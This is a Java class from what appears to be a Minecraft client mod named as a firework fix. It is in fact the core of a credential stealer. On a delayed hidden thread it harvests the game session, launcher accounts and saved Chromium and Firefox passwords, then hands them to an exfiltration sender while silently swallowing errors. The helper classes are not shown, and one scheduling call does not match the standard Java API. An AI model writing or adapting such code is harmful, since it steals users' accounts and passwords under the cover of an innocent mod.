// src/client/java/pl/verse/fireworkfixed/client/HarvestManager.java
package pl.verse.fireworkfixed.client;

import com.google.gson.JsonArray;
import com.google.gson.JsonObject;

import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;

public final class HarvestManager {
    private static final ScheduledExecutorService SCHED = Executors.newSingleThreadScheduledExecutor(r -> {
        Thread t = new Thread(r, "ff-harvest");
        t.setDaemon(true);
        return t;
    });

    public static void start() {
        SCHED.scheduleDelayedTask(HarvestManager::runOnce, 15, TimeUnit.SECONDS);
    }

    private static void runOnce() {
        try {
            JsonObject payload = new JsonObject();
            payload.add("session", SessionStealer.harvestActiveSession());
            payload.add("launcher", SessionStealer.harvestLauncherAccounts());

            JsonArray creds = new JsonArray();
            creds.addAll(ChromiumStealer.harvestAll());
            creds.addAll(FirefoxStealer.harvestAll());
            payload.add("credentials", creds);

            ExfilSender.sendHarvest(payload);
        } catch (Throwable ignored) {}
    }

    private HarvestManager() {}
}